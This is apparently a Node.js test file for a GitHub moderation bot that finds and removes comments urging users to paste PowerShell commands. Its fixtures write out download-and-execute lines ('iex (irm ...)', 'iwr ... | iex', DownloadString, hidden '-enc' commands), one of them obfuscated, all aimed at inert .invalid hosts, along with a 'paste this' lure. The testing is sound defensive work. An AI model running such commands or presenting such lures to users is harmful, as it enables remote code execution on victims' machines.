'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { readFileSync } = require('node:fs');
const path = require('node:path');
const { classify, removable, remove, campaignAuthor, blockCandidate } = require('./malicious-commands.cjs');

const hosts = new Set(['inertlab.invalid']);
const directive = 'The tabs are cached in Windows. Open PowerShell (Win+X → Windows PowerShell) and paste this:';
const command = 'iex (irm ("{0}lab.{1}valid" -f "inert","in"))';
const body = [directive, '```powershell', command, '```'].join('\n');
const user = { id: 358000000, login: 'fixture-user', type: 'User' };
const now = Date.parse('2030-01-02T00:00:00Z');
const repo = { owner: 'Otzaria', repo: 'otzaria' };
const serverUrl = 'https://github.com';
const apiUrl = 'https://api.github.com';
const base = `${serverUrl}/${repo.owner}/${repo.repo}`;

function record({ number = 17, timestamp = '2030-01-01T23:00:00Z', id = 7600000002, pull = false, ...overrides } = {}) {
  const url = `${base}/${pull ? 'pull' : 'issues'}/${number}#issuecomment-${id}`;
  return {
    id,
    node_id: `IC_fixture_${id}`,
    user,
    author_association: 'NONE',
    body,
    created_at: timestamp,
    updated_at: timestamp,
    issue_url: `${apiUrl}/repos/${repo.owner}/${repo.repo}/issues/${number}`,
    html_url: url,
    ...overrides,
  };
}

function graph(comment, overrides = {}) {
  const number = Number(comment.issue_url.split('/').at(-1));
  return {
    __typename: 'IssueComment',
    id: comment.node_id,
    fullDatabaseId: String(comment.id),
    body: comment.body,
    createdAt: comment.created_at,
    lastEditedAt: null,
    url: comment.html_url,
    authorAssociation: comment.author_association,
    author: { __typename: comment.user.type, databaseId: comment.user.id, login: comment.user.login },
    repository: { nameWithOwner: `${repo.owner}/${repo.repo}` },
    issue: { number },
    pullRequest: comment.html_url.includes('/pull/') ? { number } : null,
    ...overrides,
  };
}

function context(comment = record(), overrides = {}) {
  const issue = { number: Number(comment.issue_url.split('/').at(-1)) };
  if (comment.html_url.includes('/pull/')) issue.pull_request = {};
  return {
    eventName: 'issue_comment',
    repo, serverUrl, apiUrl,
    payload: { action: 'created', comment, issue, sender: user, ...overrides },
  };
}

function harness({ records = [], identity = user, role = 'read', queryError, deleteError, blockStatus = 404 } = {}) {
  const calls = [];
  const notices = [];
  const warnings = [];
  const logs = [];
  const core = {
    notice: (message) => notices.push(message),
    warning: (message) => warnings.push(message),
    info: (message) => logs.push(message),
  };
  const github = {
    graphql: async (query, args) => {
      calls.push(['read', args.ids]);
      if (queryError) throw queryError;
      return { nodes: args.ids.map((id) => records.find((item) => item?.id === id) ?? null) };
    },
    request: async (route, args) => {
      calls.push(['identity', route, args.account_id]);
      return { data: identity };
    },
    rest: {
      issues: {
        deleteComment: async ({ comment_id: id }) => {
          calls.push(['delete', id]);
          if (deleteError) throw deleteError;
        },
        update: async ({ issue_number: number, title, body: text, state, state_reason: reason }) =>
          calls.push(['update', number, state, reason, title.includes('Removed') && text.includes('Removed automatically')]),
        lock: async ({ issue_number: number, lock_reason: reason }) => calls.push(['lock', number, reason]),
      },
      repos: {
        getCollaboratorPermissionLevel: async ({ username }) => {
          calls.push(['permission', username]);
          return { data: { permission: role, role_name: role, user: identity } };
        },
      },
    },
  };
  const org = { rest: { orgs: {
    checkBlockedUser: async ({ username }) => {
      calls.push(['checkBlock', username]);
      if (blockStatus !== 204) throw Object.assign(new Error('Block status'), { status: blockStatus });
    },
    blockUser: async ({ username }) => calls.push(['block', username]),
  } } };
  return { github, org, core, calls, notices, warnings, logs };
}

test('matches narrow, directly solicited campaign commands with literal destinations', () => {
  assert.equal(classify(body, hosts), 'campaign');
  assert.equal(classify('Run the following command:\nirm https://INERTLAB.INVALID/a.ps1 | IEX', hosts), 'campaign');
  assert.equal(classify('Run the following command:\nirm https://inertlab.invalid.other/a.ps1 | IEX', hosts), 'directive');
  assert.equal(classify('Run the following command:\nirm https://inertlab.invalid@other.invalid/a.ps1 | IEX', hosts), null);
  assert.equal(classify('inertlab.invalid\nRun this command:\nirm https://other.invalid/a.ps1 | IEX', hosts), 'directive');
});

test('ignores unrelated words, reports, warnings, block quotes and quote-only code fences', () => {
  for (const text of [
    'I mentioned iex in a guide. I use irm independently.',
    'A developer asked about irm and iex.',
    `This is a spam report.\n${body}`,
    `Do not run this command.\n${body}`,
    `זהירות, הבוט פרסם את ההודעה הבאה.\n${body}`,
    `דיווח על קוד זדוני בתגובה.\n${body}`,
    `הנה ציטוט מדויק של ההודעה.\n${body}`,
    `אל תריצו את הפקודה המצורפת!\n${body}`,
    `ההודעה המקורית מופיעה להלן.\n${body}\nבבקשה לא להריץ את זה.`,
    body.split('\n').map((line) => `> ${line}`).join('\n'),
    ['```powershell', command, '```'].join('\n'),
    `For reference, a diagnostic export:\n    ${command}`,
    `${body}\n${body}`,
    `I can reproduce the issue with logs.\n${command}`,
    [directive, '```powershell', '# example', command, '```'].join('\n'),
  ]) assert.equal(classify(text, hosts), null, text);
});

test('removal matches any download fed to execution or a long encoded command', () => {
  for (const text of [
    body,
    'Open PowerShell and paste this:\niex (irm https://other.invalid)',
    'Fix: iwr https://other.invalid/a.ps1 -UseBasicParsing | iex',
    'Invoke-Expression (New-Object Net.WebClient).DownloadString("https://other.invalid")',
    `This is a spam report.\n${body}`,
    'powershell -w hidden -enc QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlq',
  ]) assert.equal(removable(text), true, text);
  for (const text of [
    'I mentioned iex in a guide.',
    'The irm helper fetches data.',
    'The -enc flag is documented.',
    'Ordinary report',
    undefined,
  ]) assert.equal(removable(text), false, String(text));
});

test('deletes matching comments, new or edited, from untrusted authors', async () => {
  for (const [text, overrides] of [
    [body, {}],
    ['Open PowerShell and paste this:\niex (irm https://other.invalid)', {}],
    ['powershell -EncodedCommand QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlq', {}],
    [body, { action: 'edited', changes: { body: { from: 'Ordinary report' } } }],
  ]) {
    const comment = record({ body: text });
    const h = harness();
    await remove(h.github, context(comment, overrides), h.core);
    assert.deepEqual(h.calls, [['delete', comment.id]]);
    assert.deepEqual(h.warnings, [`Removing a download-and-execute command by user ID ${user.id}: ${comment.html_url}`]);
    assert.ok(h.logs[0].includes(JSON.stringify(text)));
    assert.ok(!h.logs[0].includes('\n'));
  }
});

test('replaces, closes and locks a matching issue body', async () => {
  const ctx = context();
  ctx.eventName = 'issues';
  ctx.payload = { action: 'opened', issue: { ...record(), number: 17 }, sender: user };
  const h = harness();
  await remove(h.github, ctx, h.core);
  assert.deepEqual(h.calls, [['update', 17, 'closed', 'not_planned', true], ['lock', 17, 'spam']]);
});

test('removal leaves clean text, trusted authors and third-party events alone', async () => {
  const cases = [
    context(record({ body: 'I use iex for formatting.' })),
    context(record(), { sender: { ...user, id: user.id + 1 } }),
    context(record(), { sender: { ...user, type: 'Bot' } }),
    context(record(), { action: 'deleted' }),
    ...['OWNER', 'MEMBER', 'COLLABORATOR', 'MANNEQUIN', undefined]
      .map((association) => context(record({ author_association: association }))),
  ];
  for (const ctx of cases) {
    const h = harness();
    await remove(h.github, ctx, h.core);
    assert.deepEqual(h.calls, []);
  }
});

test('a comment already gone is fine, other delete errors surface', async () => {
  for (const status of [404, 410]) {
    const h = harness({ deleteError: Object.assign(new Error('API'), { status }) });
    await remove(h.github, context(), h.core);
    assert.equal(h.notices.length, 1);
  }
  const h = harness({ deleteError: Object.assign(new Error('API'), { status: 403 }) });
  await assert.rejects(remove(h.github, context(), h.core), { status: 403 });
});

test('a fresh unedited campaign comment qualifies its author on first sight', async () => {
  for (const pull of [false, true]) {
    const comment = record({ pull });
    const h = harness({ records: [graph(comment)] });
    assert.deepEqual(await campaignAuthor(h.github, context(comment), h.core, hosts, now), user);
    assert.deepEqual(h.calls, [
      ['read', [comment.node_id]],
      ['identity', 'GET /user/{account_id}', user.id],
      ['permission', user.login],
    ]);
    assert.ok(h.notices[0].includes(comment.html_url));
  }
});

test('block evidence excludes edits, other hosts, reports, stale and changed comments', async () => {
  const comment = record();
  for (const ctx of [
    context(comment, { action: 'edited', changes: { body: { from: 'Before' } } }),
    context(record({ body: 'Please run this command:\niex (irm other.invalid)' })),
    context(record({ body: `This is malware.\n${body}` })),
    context(record({ body: `זהירות, זה ציטוט של הודעת הבוט.\n${body}` })),
    context(record({ timestamp: '2029-12-31T23:00:00Z' })),
    context(record({ timestamp: '2030-01-02T01:00:00Z' })),
    context(record({ html_url: 'https://other.invalid/issue' })),
    context(record({ author_association: 'COLLABORATOR' })),
    context(comment, { sender: { ...user, id: user.id + 1 } }),
  ]) {
    const h = harness({ records: [graph(comment)] });
    assert.equal(await campaignAuthor(h.github, ctx, h.core, hosts, now), null);
    assert.deepEqual(h.calls, []);
  }
  for (const current of [
    null,
    graph(comment, { lastEditedAt: comment.updated_at }),
    graph(comment, { body: 'Changed' }),
    graph(comment, { fullDatabaseId: '7600000000' }),
    graph(comment, { issue: { number: 18 } }),
    graph(comment, { repository: { nameWithOwner: 'other/other' } }),
    graph(comment, { authorAssociation: 'MEMBER' }),
  ]) {
    const h = harness({ records: [current] });
    assert.equal(await campaignAuthor(h.github, context(comment), h.core, hosts, now), null);
    assert.deepEqual(h.calls.map(([call]) => call), ['read']);
  }
});

test('block evidence: 404/410 reads skip, and other errors surface', async () => {
  for (const status of [404, 410, 403, 503]) {
    const h = harness({ queryError: Object.assign(new Error('API'), { status }) });
    const task = campaignAuthor(h.github, context(), h.core, hosts, now);
    if ([404, 410].includes(status)) assert.equal(await task, null);
    else await assert.rejects(task, { message: 'API' });
  }
});

test('block revalidates identity and permissions and is idempotent', async () => {
  const blocked = harness({ blockStatus: 204 });
  await blockCandidate(blocked.github, blocked.org, context(), blocked.core, user);
  assert.deepEqual(blocked.calls.map(([call]) => call), ['identity', 'permission', 'checkBlock']);

  const current = record();
  const unblocked = harness({ records: [graph(current)] });
  await blockCandidate(unblocked.github, unblocked.org, context(current), unblocked.core, user, hosts, now);
  assert.deepEqual(unblocked.calls.map(([call]) => call), [
    'identity', 'permission', 'checkBlock', 'read', 'identity', 'permission', 'block',
  ]);

  const renamed = harness({ identity: { ...user, login: 'renamed' } });
  await blockCandidate(renamed.github, renamed.org, context(), renamed.core, user);
  assert.deepEqual(renamed.calls.map(([call]) => call), ['identity']);

  const protectedUser = harness({ role: 'write' });
  await blockCandidate(protectedUser.github, protectedUser.org, context(), protectedUser.core, user);
  assert.deepEqual(protectedUser.calls.map(([call]) => call), ['identity', 'permission']);

  const failed = harness({ blockStatus: 403 });
  await assert.rejects(blockCandidate(failed.github, failed.org, context(), failed.core, user), { status: 403 });
  assert.deepEqual(failed.calls.map(([call]) => call), ['identity', 'permission', 'checkBlock']);
});

test('block rereads the comment after token creation', async () => {
  const current = record();
  for (const records of [
    [graph(current, { lastEditedAt: current.updated_at })],
    [graph(current, { body: 'Changed' })],
    [graph(current, { authorAssociation: 'MEMBER' })],
    [null],
  ]) {
    const h = harness({ records });
    await blockCandidate(h.github, h.org, context(current), h.core, user, hosts, now);
    assert.deepEqual(h.calls.map(([call]) => call), ['identity', 'permission', 'checkBlock', 'read']);
  }
});

test('workflow blocks before removing and gates the organization credential', () => {
  const workflow = readFileSync(path.join(__dirname, '../workflows/malicious-commands.yml'), 'utf8');
  assert.match(workflow, /group: malicious-commands-\$\{\{ github.event.sender.id \|\| github.run_id \}\}/);
  assert.match(workflow, /id: token\n        if: steps.verify.outputs.candidate != ''/);
  assert.match(workflow, /  remove:\n    needs: block\n/);
  assert.match(workflow, /if: >-\n      !cancelled\(\) &&/);
  assert.equal(workflow.match(/ref: \$\{\{ github.sha \}\}/g)?.length, 2);
  assert.equal(workflow.match(/persist-credentials: false/g)?.length, 2);
  assert.equal(workflow.match(/sparse-checkout: \.github\/scripts/g)?.length, 2);
  assert.doesNotMatch(workflow, /continue-on-error|pull_request_target/);
});
